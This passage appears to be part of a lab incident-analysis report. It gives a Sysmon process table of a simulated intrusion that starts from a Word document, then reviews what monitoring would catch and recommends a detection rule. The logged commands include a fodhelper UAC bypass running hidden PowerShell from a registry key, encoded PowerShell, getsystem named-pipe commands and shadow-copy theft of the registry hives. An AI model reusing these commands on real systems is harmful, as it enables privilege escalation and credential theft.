| 2026-10-06 01:41:06 | `fodhelper.exe` (5236) | `cmd.exe` (3436) | `C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:41:07 | `powershell.exe` (196) | `fodhelper.exe` (5236) | `C:\Windows\SysWOW64\WindowsPowershell\v1.0\powershell.exe" -nop -w hidden -c "IEX (Get-ItemProperty -Path HKCU:\Software\Classes\ms-settings\shell\open\command -Name foVygwvC).foVygwvC` |
| 2026-10-06 01:41:08 | `csc.exe` (5460) | `powershell.exe` (196) | `C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe" /noconfig /fullpaths @"C:\Users\champuser\AppData\Local\Temp\jpw1xxeg\jpw1xxeg.cmdline` |
| 2026-10-06 01:41:08 | `cvtres.exe` (4204) | `csc.exe` (5460) | `C:\Windows\Microsoft.NET\Framework\v4.0.30319\cvtres.exe /NOLOGO /READONLY /MACHINE:IX86 "/OUT:C:\Users\CHAMPU~1\AppData\Local\Temp\RESBB03.tmp" "c:\Users\champuser\AppData\Local\Temp\jpw1xxeg\CSC66751B5263014A199EFAFB156DC8D2C2.TMP` |
| 2026-10-06 01:42:40 | `WerFault.exe` (1624) | `powershell.exe` (196) | `C:\Windows\SysWOW64\WerFault.exe -u -p 196 -s 3032` |
| 2026-10-06 01:42:56 | `cmd.exe` (3732) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:42:56 | `whoami.exe` (5072) | `cmd.exe` (3732) | `whoami  /groups` |
| 2026-10-06 01:42:57 | `cmd.exe` (4284) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:42:57 | `whoami.exe` (5084) | `cmd.exe` (4284) | `whoami  /groups` |
| 2026-10-06 01:42:57 | `cmd.exe` (3096) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:42:57 | `whoami.exe` (3840) | `cmd.exe` (3096) | `whoami  /groups` |
| 2026-10-06 01:42:57 | `cmd.exe` (4136) | `launcher.exe` (3468) | `C:\Windows\Sysnative\cmd.exe /c C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:42:57 | `fodhelper.exe` (1144) | `cmd.exe` (4136) | `C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:42:57 | `fodhelper.exe` (1404) | `cmd.exe` (4136) | `C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:42:57 | `fodhelper.exe` (3992) | `cmd.exe` (4136) | `C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:42:58 | `powershell.exe` (2408) | `fodhelper.exe` (3992) | `C:\Windows\SysWOW64\WindowsPowershell\v1.0\powershell.exe" -nop -w hidden -c "IEX (Get-ItemProperty -Path HKCU:\Software\Classes\ms-settings\shell\open\command -Name XDMexpRF).XDMexpRF` |
| 2026-10-06 01:42:59 | `csc.exe` (4348) | `powershell.exe` (2408) | `C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe" /noconfig /fullpaths @"C:\Users\champuser\AppData\Local\Temp\nz0x3dfo\nz0x3dfo.cmdline` |
| 2026-10-06 01:42:59 | `cvtres.exe` (2128) | `csc.exe` (4348) | `C:\Windows\Microsoft.NET\Framework\v4.0.30319\cvtres.exe /NOLOGO /READONLY /MACHINE:IX86 "/OUT:C:\Users\CHAMPU~1\AppData\Local\Temp\RES6C5D.tmp" "c:\Users\champuser\AppData\Local\Temp\nz0x3dfo\CSC8A16800BE4114146B96E428D84661997.TMP` |
| 2026-10-06 01:45:23 | `cmd.exe` (1764) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:45:23 | `whoami.exe` (3028) | `cmd.exe` (1764) | `whoami  /groups` |
| 2026-10-06 01:45:23 | `cmd.exe` (3412) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:45:23 | `whoami.exe` (5528) | `cmd.exe` (3412) | `whoami  /groups` |
| 2026-10-06 01:45:23 | `cmd.exe` (260) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:45:23 | `whoami.exe` (3524) | `cmd.exe` (260) | `whoami  /groups` |
| 2026-10-06 01:45:24 | `cmd.exe` (4176) | `launcher.exe` (3468) | `C:\Windows\Sysnative\cmd.exe /c C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:45:24 | `fodhelper.exe` (352) | `cmd.exe` (4176) | `C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:45:24 | `fodhelper.exe` (3732) | `cmd.exe` (4176) | `C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:45:24 | `fodhelper.exe` (348) | `cmd.exe` (4176) | `C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:45:24 | `powershell.exe` (6040) | `fodhelper.exe` (348) | `C:\Windows\SysWOW64\WindowsPowershell\v1.0\powershell.exe" -nop -w hidden -c "IEX (Get-ItemProperty -Path HKCU:\Software\Classes\ms-settings\shell\open\command -Name CSzgZrOW).CSzgZrOW` |
| 2026-10-06 01:45:25 | `csc.exe` (4788) | `powershell.exe` (6040) | `C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe" /noconfig /fullpaths @"C:\Users\champuser\AppData\Local\Temp\ndpsnhji\ndpsnhji.cmdline` |
| 2026-10-06 01:45:25 | `cvtres.exe` (1660) | `csc.exe` (4788) | `C:\Windows\Microsoft.NET\Framework\v4.0.30319\cvtres.exe /NOLOGO /READONLY /MACHINE:IX86 "/OUT:C:\Users\CHAMPU~1\AppData\Local\Temp\RESA759.tmp" "c:\Users\champuser\AppData\Local\Temp\ndpsnhji\CSC362591B290BD43DDA8832A83EDE66182.TMP` |
| 2026-10-06 01:46:50 | `cmd.exe` (1480) | `services.exe` (616) | `cmd.exe /c echo cnyfoj > \\.\pipe\cnyfoj` |
| 2026-10-06 01:48:58 | `WerFault.exe` (4232) | `powershell.exe` (6040) | `C:\Windows\SysWOW64\WerFault.exe -u -p 6040 -s 3040` |
| 2026-10-06 01:58:47 | `cmd.exe` (4384) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:58:47 | `whoami.exe` (3136) | `cmd.exe` (4384) | `whoami  /groups` |
| 2026-10-06 01:58:48 | `cmd.exe` (5052) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:58:48 | `whoami.exe` (5376) | `cmd.exe` (5052) | `whoami  /groups` |
| 2026-10-06 01:58:48 | `cmd.exe` (556) | `launcher.exe` (3468) | `cmd.exe /c whoami /groups` |
| 2026-10-06 01:58:48 | `whoami.exe` (5628) | `cmd.exe` (556) | `whoami  /groups` |
| 2026-10-06 01:58:48 | `cmd.exe` (5132) | `launcher.exe` (3468) | `C:\Windows\Sysnative\cmd.exe /c C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:58:48 | `fodhelper.exe` (1284) | `cmd.exe` (5132) | `C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:58:48 | `fodhelper.exe` (5064) | `cmd.exe` (5132) | `C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:58:48 | `fodhelper.exe` (6100) | `cmd.exe` (5132) | `C:\Windows\System32\fodhelper.exe` |
| 2026-10-06 01:58:49 | `powershell.exe` (196) | `fodhelper.exe` (6100) | `C:\Windows\SysWOW64\WindowsPowershell\v1.0\powershell.exe" -nop -w hidden -c "IEX (Get-ItemProperty -Path HKCU:\Software\Classes\ms-settings\shell\open\command -Name JfUuUSSX).JfUuUSSX` |
| 2026-10-06 01:58:50 | `csc.exe` (416) | `powershell.exe` (196) | `C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe" /noconfig /fullpaths @"C:\Users\champuser\AppData\Local\Temp\iueremvz\iueremvz.cmdline` |
| 2026-10-06 01:58:50 | `cvtres.exe` (400) | `csc.exe` (416) | `C:\Windows\Microsoft.NET\Framework\v4.0.30319\cvtres.exe /NOLOGO /READONLY /MACHINE:IX86 "/OUT:C:\Users\CHAMPU~1\AppData\Local\Temp\RESEF44.tmp" "c:\Users\champuser\AppData\Local\Temp\iueremvz\CSCCB0C1F3C7954256BAA323FEB25A2B1F.TMP` |
| 2026-10-06 01:59:13 | `cmd.exe` (5116) | `services.exe` (616) | `cmd.exe /c echo zyfike > \\.\pipe\zyfike` |
| 2026-10-06 02:14:31 | `cscript.exe` (2416) | `launcher.exe` (3468) | `cscript "" -d -p ` |
| 2026-10-06 02:14:32 | `cscript.exe` (3896) | `launcher.exe` (3468) | `cscript "" -d -p ` |
| 2026-10-06 02:14:32 | `powershell.exe` (4484) | `launcher.exe` (3468) | `powershell.exe -EncodedCommand JgAoAFsAcwBjAHIAaQBwAHQAYgBsAG8AYwBrAF0AOgA6AGMAc…` |
| 2026-10-06 02:14:37 | `powershell.exe` (5784) | `launcher.exe` (3468) | `powershell.exe -EncodedCommand JgAoAFsAcwBjAHIAaQBwAHQAYgBsAG8AYwBrAF0AOgA6AGMAc…` |
| 2026-10-06 02:14:43 | `cscript.exe` (5944) | `launcher.exe` (3468) | `cscript "" -d -p ` |
| 2026-10-06 02:14:44 | `powershell.exe` (5420) | `launcher.exe` (3468) | `powershell -NoProfile -Command "$h = @{}; Get-ExecutionPolicy -List \| ForEach-Object { $h[$_.Scope.ToString()] = $_.ExecutionPolicy.ToString() }; $h \| ConvertTo-Json` |
| 2026-10-06 02:14:47 | `cmd.exe` (5392) | `launcher.exe` (3468) | `cmd.exe /c "echo. \| powershell get-host` |
| 2026-10-06 02:14:47 | `cmd.exe` (4588) | `cmd.exe` (5392) | `C:\Windows\system32\cmd.exe  /S /D /c" echo. ` |
| 2026-10-06 02:14:47 | `powershell.exe` (3196) | `cmd.exe` (5392) | `powershell  get-host` |
| 2026-10-06 02:14:49 | `cmd.exe` (4176) | `launcher.exe` (3468) | `cmd.exe /c "echo. \| powershell get-host` |
| 2026-10-06 02:14:49 | `cmd.exe` (4780) | `cmd.exe` (4176) | `C:\Windows\system32\cmd.exe  /S /D /c" echo. ` |
| 2026-10-06 02:14:49 | `powershell.exe` (204) | `cmd.exe` (4176) | `powershell  get-host` |
| 2026-10-06 02:14:51 | `cmd.exe` (556) | `launcher.exe` (3468) | `cmd.exe /c "echo. \| powershell get-host` |
| 2026-10-06 02:14:51 | `cmd.exe` (6004) | `cmd.exe` (556) | `C:\Windows\system32\cmd.exe  /S /D /c" echo. ` |
| 2026-10-06 02:14:51 | `powershell.exe` (3024) | `cmd.exe` (556) | `powershell  get-host` |
| 2026-10-06 02:14:53 | `cmd.exe` (6060) | `launcher.exe` (3468) | `cmd.exe /c "echo. \| powershell get-host` |
| 2026-10-06 02:14:53 | `cmd.exe` (1288) | `cmd.exe` (6060) | `C:\Windows\system32\cmd.exe  /S /D /c" echo. ` |
| 2026-10-06 02:14:53 | `powershell.exe` (2120) | `cmd.exe` (6060) | `powershell  get-host` |
| 2026-10-06 02:18:13 | `cmd.exe` (108) | `powershell.exe` (196) | `C:\Windows\system32\cmd.exe exe` |
| 2026-10-06 02:18:30 | `vssadmin.exe` (5124) | `cmd.exe` (108) | `vssadmin  create shadow /for=C` |
| 2026-10-06 02:19:48 | `vssadmin.exe` (4348) | `cmd.exe` (108) | `vssadmin  create shadow /for=C:` |
| 2026-10-06 02:29:00 | `WMIC.exe` (1076) | `cmd.exe` (108) | `wmic  shadowcopy call create Volume="C:\` |
| 2026-10-06 02:29:32 | `vssadmin.exe` (4032) | `cmd.exe` (108) | `vssadmin  list shadows` |
| 2026-10-06 02:38:47 | `powershell.exe` (4220) | `cmd.exe` (108) | `powershell` |
| 2026-10-06 02:42:42 | `powershell.exe` (4752) | `cmd.exe` (108) | `powershell  Compress-Archive -Path "C:\Users\Public\vsc_mount\Windows\System32\config" -DestinationPath "C:\Users\Public\vsc_backup.zip" -Force` |

**What the table covers:**

Initial payload: 9 Word launches of Normaldoc.docx, each followed by cmd /c launcher.exe. launcher.exe itself ran 5 times (PIDs 5644, 6596, 5472, 5080, 3468).

**Children of the RAT and the enum script:**

The enum666.ps1 run: about 20 discovery commands.

The repeated cscript / encoded PowerShell / get-host checks.

The ualapi.dll executables dropped in Temp, followed by net stop spooler and the reboots.

**Privilege escalation:** 5 fodhelper attempts, each with its whoami /groups checks, the hidden High-integrity PowerShell, csc.exe/cvtres.exe and the WerFault crash. Then 2 getsystem named-pipe commands.

**Exfiltration staging:** the SYSTEM cmd.exe (PID 108) running vssadmin and wmic shadowcopy, then Compress-Archive creating vsc_backup.zip.

**Analysis**

Standard monitoring would likely have caught the noisier later stages but not the initial foothold or the C2 channel. Only 45 of the 437 attack-related events carried a Sysmon technique tag. The tagged ones were the getsystem service creation (T1031/T1050), the fodhelper UAC-bypass registry writes (T1042), and the Run-key and Startup-folder persistence (T1060/T1023). The Word → launcher.exe execution, the encoded PowerShell, the enumeration burst and the shadow-copy SAM theft were logged but untagged, so they would only alert through SIEM rules such as Sigma. The internal C2 traffic, the in-memory Meterpreter activity, the exfiltration of vsc_backup.zip and the Print Spooler ualapi.dll activity likely went unnoticed. Defender's engine (MsMpEng.exe) touched launcher.exe five times shortly after it was written, yet it executed each time; without the Defender Operational log, there's no evidence an alert was raised.

## 3. Recommendations

Since it all started with a word doc being opened I would recommend to start improving there. I would improve the detection logic for phase . Add a rule that alerts when Word starts a shell, and treats it as high confidence when that comes right after Word writes a .exe and connectes to a internal IP.
